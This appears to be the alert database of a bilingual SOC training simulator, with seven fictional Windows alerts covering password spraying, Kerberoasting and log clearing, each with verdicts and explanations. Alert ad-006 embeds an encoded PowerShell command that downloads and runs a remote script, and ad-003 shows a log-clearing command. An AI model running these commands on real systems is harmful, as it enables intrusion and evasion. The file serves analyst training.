// SOC Simulator: alert database.
// verdict: "attack" | "benign" | "fp"
// actions: accepted actions, the first one is the best.
// Rule names stay neutral: they say what fired, never what it means.
// Enrichment holds raw facts only, no conclusions. The player connects the dots.
// All hosts, users and IPs are fictional (RFC 5737 documentation ranges for external IPs).
// Style rule: no long dashes in any text.

window.ALERTS = [
  {
    id: "ad-001",
    topic: "ad",
    severity: "high",
    ruleId: "WIN-AUTH-011",
    rule: { ru: "Множественные ошибки аутентификации", en: "Multiple authentication failures" },
    query: "source=WinSecurity EventID=4625 | stats count, dc(TargetUserName) by IpAddress | where count > 50",
    hist: { start: "03:09", step: 1, data: [0, 0, 0, 12, 26, 31, 29, 33, 28, 30, 25, 4, 1, 0] },
    events: [
      { t: "03:12:41", eid: 4625, host: "RDP-GW01", user: "a.smirnov", src: "203.0.113.45", info: "LogonType=10 Status=0xC000006A" },
      { t: "03:12:43", eid: 4625, host: "RDP-GW01", user: "d.orlova", src: "203.0.113.45", info: "LogonType=10 Status=0xC000006A" },
      { t: "03:12:44", eid: 4625, host: "RDP-GW01", user: "admin", src: "203.0.113.45", info: "LogonType=10 Status=0xC0000064" },
      { t: "03:12:46", eid: 4625, host: "RDP-GW01", user: "m.belova", src: "203.0.113.45", info: "LogonType=10 Status=0xC000006A" },
      { more: { ru: "ещё 210 событий 4625 за 9 мин, 187 уникальных учёток", en: "210 more 4625 events in 9 min, 187 unique accounts" } },
      { t: "03:21:07", eid: 4624, host: "RDP-GW01", user: "k.volkov", src: "203.0.113.45", info: "LogonType=10" }
    ],
    enrich: [
      { title: { ru: "Актив", en: "Asset" }, name: "RDP-GW01", rows: [
        [{ ru: "Роль", en: "Role" }, { ru: "RDP-шлюз", en: "RDP gateway" }],
        [{ ru: "Доступ из интернета", en: "Internet-facing" }, { ru: "да, TCP/3389", en: "yes, TCP/3389" }],
        [{ ru: "Критичность", en: "Criticality" }, { ru: "высокая", en: "high" }]
      ]},
      { title: { ru: "IP-адрес", en: "IP address" }, name: "203.0.113.45", rows: [
        [{ ru: "Тип", en: "Type" }, { ru: "внешний", en: "external" }],
        [{ ru: "Первое появление", en: "First seen" }, "22.12 03:12:41"],
        [{ ru: "Репутация (TI)", en: "Reputation (TI)" }, { ru: "нет данных", en: "no data" }]
      ]}
    ],
    verdict: "attack",
    actions: ["escalate", "block_account", "block_ip"],
    mitre: "T1110.003 Password Spraying",
    explain: {
      ru: "Password spraying: один внешний IP перебирает сотни разных учёток. 0xC000006A означает неверный пароль, 0xC0000064 означает, что учётки не существует. Главное в последней строке: 4624 с LogonType 10, то есть вход по RDP успешен, и учётка k.volkov скомпрометирована. Это уже инцидент: эскалировать, заблокировать k.volkov и сбросить пароль, заблокировать IP. Отдельный вопрос: почему RDP открыт в интернет без VPN и MFA.",
      en: "Password spraying: one external IP tries hundreds of different accounts. 0xC000006A means wrong password, 0xC0000064 means the account does not exist. The key is the last line: 4624 with LogonType 10 is a successful RDP logon, so k.volkov is compromised. This is an incident now: escalate, disable k.volkov and reset the password, block the IP. Separate question: why is RDP exposed to the internet without VPN and MFA?"
    }
  },
  {
    id: "ad-002",
    topic: "ad",
    severity: "medium",
    ruleId: "WIN-AUTH-014",
    rule: { ru: "Блокировка учётной записи после ошибок входа", en: "Account lockout after failed logons" },
    query: "source=WinSecurity (EventID=4625 OR EventID=4740) TargetUserName=e.ivanova | timechart span=1m count",
    hist: { start: "09:00", step: 1, data: [0, 0, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 1, 0] },
    events: [
      { t: "09:02:10", eid: 4625, host: "DC01", user: "e.ivanova", src: "10.10.5.20", info: "LogonType=3 WorkstationName=MAIL01 Status=0xC000006A" },
      { t: "09:02:41", eid: 4625, host: "DC01", user: "e.ivanova", src: "10.10.5.20", info: "LogonType=3 WorkstationName=MAIL01 Status=0xC000006A" },
      { t: "09:03:11", eid: 4625, host: "DC01", user: "e.ivanova", src: "10.10.5.20", info: "LogonType=3 WorkstationName=MAIL01 Status=0xC000006A" },
      { t: "09:03:42", eid: 4625, host: "DC01", user: "e.ivanova", src: "10.10.5.20", info: "LogonType=3 WorkstationName=MAIL01 Status=0xC000006A" },
      { more: { ru: "ещё 19 таких же событий, интервал 30-31 с", en: "19 more identical events, 30-31 s apart" } },
      { t: "09:13:40", eid: 4740, host: "DC01", user: "e.ivanova", src: "", info: "CallerComputerName=MAIL01" }
    ],
    enrich: [
      { title: { ru: "Пользователь", en: "User" }, name: "e.ivanova", rows: [
        [{ ru: "Отдел", en: "Department" }, { ru: "бухгалтерия", en: "accounting" }],
        [{ ru: "Последняя смена пароля", en: "Last password change" }, "21.12 17:40"],
        [{ ru: "Устройства", en: "Devices" }, { ru: "ноутбук WS-ACC-09, iPhone (почта)", en: "laptop WS-ACC-09, iPhone (mail)" }]
      ]},
      { title: { ru: "Актив", en: "Asset" }, name: "MAIL01 (10.10.5.20)", rows: [
        [{ ru: "Роль", en: "Role" }, { ru: "почтовый сервер, Exchange ActiveSync", en: "mail server, Exchange ActiveSync" }],
        [{ ru: "Критичность", en: "Criticality" }, { ru: "высокая", en: "high" }]
      ]}
    ],
    verdict: "fp",
    actions: ["close"],
    mitre: "",
    explain: {
      ru: "Атаки нет. Пароль сменили вчера в 17:40, а телефон продолжает подключаться к почте со старым паролем. Попытки идут ровно раз в 30 секунд и только с почтового сервера: так выглядит автоматическая синхронизация, а не человек или скрипт атакующего. Это ложное срабатывание. Закрыть и попросить пользователя обновить пароль на телефоне. Блокировка или эскалация здесь лишняя тревога.",
      en: "No attack. The password was changed yesterday at 17:40, and the phone keeps connecting to mail with the old one. Attempts come exactly every 30 seconds and only from the mail server: that is automatic sync, not a human or an attacker's script. False positive. Close it and ask the user to update the password on her phone. Disabling or escalating would be a false alarm."
    }
  },
  {
    id: "ad-003",
    topic: "ad",
    severity: "critical",
    ruleId: "WIN-AUD-002",
    rule: { ru: "Очистка журнала аудита", en: "Audit log cleared" },
    query: "source=WinSecurity EventID=1102",
    hist: { start: "03:40", step: 1, data: [0, 0, 0, 0, 0, 0, 0, 4, 0, 0, 0, 0] },
    events: [
      { t: "03:47:02", eid: 4624, host: "DC02", user: "svc_backup", src: "10.10.20.57", info: "LogonType=3" },
      { t: "03:47:05", eid: 4672, host: "DC02", user: "svc_backup", src: "", info: "PrivilegeList=SeBackupPrivilege SeDebugPrivilege SeRestorePrivilege" },
      { t: "03:47:31", eid: 4688, host: "DC02", user: "svc_backup", src: "", info: "NewProcessName=C:\\Windows\\System32\\wevtutil.exe CommandLine=\"wevtutil cl Security\"" },
      { t: "03:47:31", eid: 1102, host: "DC02", user: "svc_backup", src: "", info: "The audit log was cleared" }
    ],
    enrich: [
      { title: { ru: "Пользователь", en: "User" }, name: "svc_backup", rows: [
        [{ ru: "Тип", en: "Type" }, { ru: "сервисная учётка", en: "service account" }],
        [{ ru: "Хосты входа за 30 дней", en: "Logon hosts, 30 days" }, "BACKUP01 (10.10.1.15)"],
        [{ ru: "Время входа за 30 дней", en: "Logon time, 30 days" }, "01:00-01:30"]
      ]},
      { title: { ru: "Актив", en: "Asset" }, name: "10.10.20.57", rows: [
        [{ ru: "Имя", en: "Name" }, "WS-ACC-14"],
        [{ ru: "Роль", en: "Role" }, { ru: "рабочая станция, бухгалтерия", en: "workstation, accounting" }]
      ]},
      { title: { ru: "Актив", en: "Asset" }, name: "DC02", rows: [
        [{ ru: "Роль", en: "Role" }, { ru: "контроллер домена", en: "domain controller" }],
        [{ ru: "Критичность", en: "Criticality" }, { ru: "критическая", en: "critical" }]
      ]}
    ],
    verdict: "attack",
    actions: ["escalate", "isolate", "block_account"],
    mitre: "T1070.001 Indicator Removal: Clear Windows Event Logs",
    explain: {
      ru: "Очистка журнала (1102) на контроллере домена почти всегда значит, что кто-то заметает следы. Здесь всё против нормы: сервисная учётка входит не со своего сервера, а с компьютера бухгалтера, ночью и не в своё время, получает привилегии (4672) и запускает wevtutil cl Security (4688). svc_backup скомпрометирована, WS-ACC-14 вероятная точка входа. Эскалировать немедленно, изолировать WS-ACC-14, заблокировать svc_backup. Если логи пересылаются в SIEM, события до очистки там сохранились.",
      en: "Clearing the log (1102) on a domain controller almost always means someone is covering their tracks. Everything is abnormal: the service account logs on from an accountant's PC instead of its own server, at the wrong time, gets privileges (4672) and runs wevtutil cl Security (4688). svc_backup is compromised and WS-ACC-14 is the likely entry point. Escalate immediately, isolate WS-ACC-14, disable svc_backup. If logs are forwarded to the SIEM, the events before the wipe are still there."
    }
  },
  {
    id: "ad-004",
    topic: "ad",
    severity: "high",
    ruleId: "WIN-GRP-005",
    rule: { ru: "Изменение привилегированной группы", en: "Privileged group membership change" },
    query: "source=WinSecurity EventID IN (4728,4732,4756) TargetUserName IN (\"Domain Admins\",\"Enterprise Admins\")",
    hist: { start: "11:00", step: 1, data: [0, 0, 0, 0, 0, 1, 0, 0, 0, 0, 0, 0] },
    events: [
      { t: "11:05:13", eid: 4728, host: "DC01", user: "adm.petrov", src: "10.10.2.11", info: "MemberName=CN=a.kuznetsov,OU=IT,DC=corp,DC=local TargetUserName=Domain Admins" }
    ],
    enrich: [
      { title: { ru: "Пользователь", en: "User" }, name: "adm.petrov", rows: [
        [{ ru: "Роль", en: "Role" }, { ru: "администратор домена", en: "domain administrator" }],
        [{ ru: "Хост", en: "Host" }, { ru: "10.10.2.11, АРМ администратора", en: "10.10.2.11, admin workstation" }]
      ]},
      { title: { ru: "Пользователь", en: "User" }, name: "a.kuznetsov", rows: [
        [{ ru: "Отдел", en: "Department" }, { ru: "ИТ, системный администратор", en: "IT, system administrator" }]
      ]},
      { title: { ru: "Service Desk", en: "Service Desk" }, name: "CHG-1042", rows: [
        [{ ru: "Статус", en: "Status" }, { ru: "одобрена", en: "approved" }],
        [{ ru: "Описание", en: "Description" }, { ru: "временно добавить a.kuznetsov в Domain Admins, миграция файлового сервера", en: "temporarily add a.kuznetsov to Domain Admins, file server migration" }],
        [{ ru: "Окно работ", en: "Change window" }, "22.12 11:00-18:00"],
        [{ ru: "Согласовал", en: "Approved by" }, { ru: "руководитель ИБ", en: "head of security" }]
      ]}
    ],
    verdict: "benign",
    actions: ["close"],
    mitre: "T1098 Account Manipulation",
    explain: {
      ru: "Добавление в Domain Admins (4728) всегда стоит проверить. Здесь всё сходится: рабочее время, это сделал администратор домена со своего АРМ, есть одобренная заявка с тем же пользователем и окном работ. Это шум: активность реальная и разрешённая. Закрыть, но поставить напоминание: в 18:00 права должны быть отозваны (событие 4729). Временные права лучше выдавать через PAM, тогда отзыв автоматический.",
      en: "Adding someone to Domain Admins (4728) always deserves a check. Here everything matches: business hours, done by a domain admin from his admin workstation, an approved ticket with the same user and change window. Benign: real and authorized. Close it, but set a reminder: the rights must be removed at 18:00 (event 4729). Temporary privileges are better granted through PAM so removal is automatic."
    }
  },
  {
    id: "ad-005",
    topic: "ad",
    severity: "high",
    ruleId: "WIN-KRB-021",
    rule: { ru: "Аномальная активность Kerberos TGS", en: "Anomalous Kerberos TGS activity" },
    query: "source=WinSecurity EventID=4769 | stats dc(ServiceName) as spn by TargetUserName, IpAddress | where spn > 15",
    hist: { start: "14:25", step: 1, data: [0, 1, 0, 0, 0, 0, 38, 0, 0, 1, 0, 0] },
    events: [
      { t: "14:31:02", eid: 4769, host: "DC01", user: "p.sokolov", src: "10.10.30.88", info: "ServiceName=MSSQLSvc/sql01.corp.local:1433 TicketEncryptionType=0x17" },
      { t: "14:31:03", eid: 4769, host: "DC01", user: "p.sokolov", src: "10.10.30.88", info: "ServiceName=HTTP/intranet.corp.local TicketEncryptionType=0x17" },
      { t: "14:31:03", eid: 4769, host: "DC01", user: "p.sokolov", src: "10.10.30.88", info: "ServiceName=svc_crm TicketEncryptionType=0x17" },
      { t: "14:31:04", eid: 4769, host: "DC01", user: "p.sokolov", src: "10.10.30.88", info: "ServiceName=svc_1c TicketEncryptionType=0x17" },
      { more: { ru: "ещё 34 события за 40 с, всего 38 разных SPN, у всех TicketEncryptionType=0x17", en: "34 more events in 40 s, 38 different SPNs in total, all TicketEncryptionType=0x17" } }
    ],
    enrich: [
      { title: { ru: "Пользователь", en: "User" }, name: "p.sokolov", rows: [
        [{ ru: "Отдел", en: "Department" }, { ru: "продажи, менеджер", en: "sales, manager" }],
        [{ ru: "Службы за 30 дней", en: "Services, 30 days" }, { ru: "3: почта, CRM, файловый сервер", en: "3: mail, CRM, file server" }]
      ]},
      { title: { ru: "Актив", en: "Asset" }, name: "10.10.30.88", rows: [
        [{ ru: "Имя", en: "Name" }, "NB-SALES-21"],
        [{ ru: "Владелец", en: "Owner" }, "p.sokolov"],
        [{ ru: "Тип", en: "Type" }, { ru: "ноутбук", en: "laptop" }]
      ]},
      { title: { ru: "Домен", en: "Domain" }, name: "corp.local", rows: [
        [{ ru: "Шифрование Kerberos по умолчанию", en: "Default Kerberos encryption" }, "AES256 (0x12)"]
      ]}
    ],
    verdict: "attack",
    actions: ["escalate", "isolate", "block_account"],
    mitre: "T1558.003 Kerberoasting",
    explain: {
      ru: "Kerberoasting: от имени обычного пользователя запрашиваются билеты (4769) ко всем сервисным учёткам с SPN, а потом их пароли подбирают офлайн. Признаки: десятки разных SPN за секунды и шифрование 0x17 (RC4) при том, что в домене по умолчанию AES. RC4 выбирают специально, его быстрее взломать. Менеджер продаж так себя не ведёт, на ноутбуке, скорее всего, работает инструмент атакующего (Rubeus, Impacket). Эскалировать, изолировать ноутбук, заблокировать p.sokolov, сервисным учёткам из списка сменить пароли на длинные. Профилактика: gMSA и отключение RC4.",
      en: "Kerberoasting: a regular account requests tickets (4769) for every service account with an SPN, then the passwords are cracked offline. Signs: dozens of different SPNs within seconds and encryption 0x17 (RC4) while the domain default is AES. RC4 is chosen on purpose because it cracks faster. A sales manager does not behave like this: the laptop is most likely running an attacker's tool (Rubeus, Impacket). Escalate, isolate the laptop, disable p.sokolov, rotate the listed service account passwords to long ones. Prevention: gMSA and disabling RC4."
    }
  },
  {
    id: "ad-006",
    topic: "ad",
    severity: "critical",
    ruleId: "WIN-SVC-007",
    rule: { ru: "Установка новой службы на сервере", en: "New service installed on a server" },
    query: "source=WinSecurity (EventID=7045 OR EventID=4697) host IN (SRV-*)",
    hist: { start: "02:08", step: 1, data: [0, 0, 0, 0, 0, 0, 3, 1, 0, 0, 0, 0] },
    events: [
      { t: "02:14:05", eid: 4624, host: "SRV-FILE01", user: "it.ivanov", src: "10.10.21.43", info: "LogonType=3 AuthenticationPackageName=NTLM" },
      { t: "02:14:06", eid: 7045, host: "SRV-FILE01", user: "it.ivanov", src: "", info: "ServiceName=WinUpd32 ImagePath=\"%COMSPEC% /Q /c powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMgAwADMALgAwAC4AMQAxADMALgA2ADYALwBzACcAKQA=\" StartType=demand ServiceAccount=LocalSystem" },
      { t: "02:14:07", eid: 4688, host: "SRV-FILE01", user: "SYSTEM", src: "", info: "NewProcessName=C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe ParentProcessName=C:\\Windows\\System32\\services.exe" }
    ],
    enrich: [
      { title: { ru: "Пользователь", en: "User" }, name: "it.ivanov", rows: [
        [{ ru: "Отдел", en: "Department" }, { ru: "ИТ, техподдержка", en: "IT, helpdesk" }],
        [{ ru: "Хосты входа за 30 дней", en: "Logon hosts, 30 days" }, "WS-IT-02 (10.10.2.40)"],
        [{ ru: "Права", en: "Rights" }, { ru: "локальный администратор на серверах", en: "local admin on servers" }]
      ]},
      { title: { ru: "Актив", en: "Asset" }, name: "10.10.21.43", rows: [
        [{ ru: "Имя", en: "Name" }, "WS-HR-03"],
        [{ ru: "Роль", en: "Role" }, { ru: "рабочая станция, отдел кадров", en: "workstation, HR" }]
      ]},
      { title: { ru: "Актив", en: "Asset" }, name: "SRV-FILE01", rows: [
        [{ ru: "Роль", en: "Role" }, { ru: "файловый сервер", en: "file server" }],
        [{ ru: "Критичность", en: "Criticality" }, { ru: "высокая", en: "high" }]
      ]}
    ],
    verdict: "attack",
    actions: ["escalate", "isolate", "block_account"],
    mitre: "T1569.002 Service Execution, T1021.002 SMB/Windows Admin Shares",
    explain: {
      ru: "Служба со случайным именем, которая запускает cmd и PowerShell с -enc, установлена ночью через сетевой вход по NTLM. Учётка техподдержки пришла не со своего АРМ, а с компьютера отдела кадров. Так работают PsExec-подобные инструменты атакующих (smbexec из Impacket). Расшифруй -enc в декодере: это загрузка и запуск скрипта с внешнего адреса. Эскалировать, изолировать SRV-FILE01 и WS-HR-03, заблокировать it.ivanov.",
      en: "A randomly named service that launches cmd and PowerShell with -enc was installed at night through an NTLM network logon. The helpdesk account came not from its own workstation but from an HR PC. This is how attacker PsExec-like tools work (Impacket smbexec). Decode the -enc in the decoder: it downloads and runs a script from an external address. Escalate, isolate SRV-FILE01 and WS-HR-03, disable it.ivanov."
    }
  },
  {
    id: "ad-007",
    topic: "ad",
    severity: "high",
    ruleId: "WIN-AUTH-011",
    rule: { ru: "Множественные ошибки аутентификации", en: "Multiple authentication failures" },
    query: "source=WinSecurity EventID=4625 | stats count, dc(TargetUserName) by IpAddress | where count > 50",
    hist: { start: "01:00", step: 5, data: [44, 61, 58, 70, 66, 52, 48, 40, 31, 12, 0, 0] },
    events: [
      { t: "01:05:11", eid: 4625, host: "SRV-APP02", user: "svc_vmscan", src: "10.10.9.5", info: "LogonType=3 Status=0xC000015B" },
      { t: "01:05:12", eid: 4625, host: "SRV-DB01", user: "svc_vmscan", src: "10.10.9.5", info: "LogonType=3 Status=0xC000015B" },
      { t: "01:05:12", eid: 4624, host: "WS-ACC-09", user: "svc_vmscan", src: "10.10.9.5", info: "LogonType=3" },
      { t: "01:05:13", eid: 4625, host: "SRV-1C01", user: "svc_vmscan", src: "10.10.9.5", info: "LogonType=3 Status=0xC000015B" },
      { more: { ru: "ещё 478 событий на 380 хостах за 50 мин, логин всегда svc_vmscan", en: "478 more events on 380 hosts in 50 min, always svc_vmscan" } }
    ],
    enrich: [
      { title: { ru: "Актив", en: "Asset" }, name: "10.10.9.5", rows: [
        [{ ru: "Имя", en: "Name" }, "SCANNER01"],
        [{ ru: "Роль", en: "Role" }, { ru: "сканер уязвимостей", en: "vulnerability scanner" }]
      ]},
      { title: { ru: "Пользователь", en: "User" }, name: "svc_vmscan", rows: [
        [{ ru: "Тип", en: "Type" }, { ru: "сервисная учётка сканера", en: "scanner service account" }]
      ]},
      { title: { ru: "Service Desk", en: "Service Desk" }, name: "CHG-1050", rows: [
        [{ ru: "Статус", en: "Status" }, { ru: "регулярная, одобрена", en: "recurring, approved" }],
        [{ ru: "Описание", en: "Description" }, { ru: "аудиторское сканирование всех подсетей с SCANNER01", en: "authenticated scan of all subnets from SCANNER01" }],
        [{ ru: "Окно работ", en: "Change window" }, { ru: "каждый вторник 01:00-03:00", en: "every Tuesday 01:00-03:00" }]
      ]},
      { title: { ru: "Календарь", en: "Calendar" }, name: "22.12.2026", rows: [
        [{ ru: "День недели", en: "Weekday" }, { ru: "вторник", en: "Tuesday" }]
      ]}
    ],
    verdict: "benign",
    actions: ["close"],
    mitre: "",
    explain: {
      ru: "То же правило, что и при password spraying, но картина другая. Источник внутренний и известный: сканер уязвимостей, своя сервисная учётка, окно регулярной заявки. 0xC000015B означает, что тип входа на этом хосте учётке не разрешён: сканер ходит везде, а права есть не везде. Это шум. Закрыть, но предложить исключение для SCANNER01 на время окна, а не отключать правило. И всегда сверяй IP с CMDB: атакующие любят прятаться за сканерами.",
      en: "Same rule as for password spraying, but a different picture. The source is internal and known: the vulnerability scanner, its own service account, the window of a recurring change. 0xC000015B means the logon type is not granted on that host: the scanner goes everywhere but has rights only on some hosts. Benign. Close it, but propose an exclusion for SCANNER01 during the window instead of disabling the rule. And always check the IP against the CMDB: attackers like to hide behind scanners."
    }
  }
];
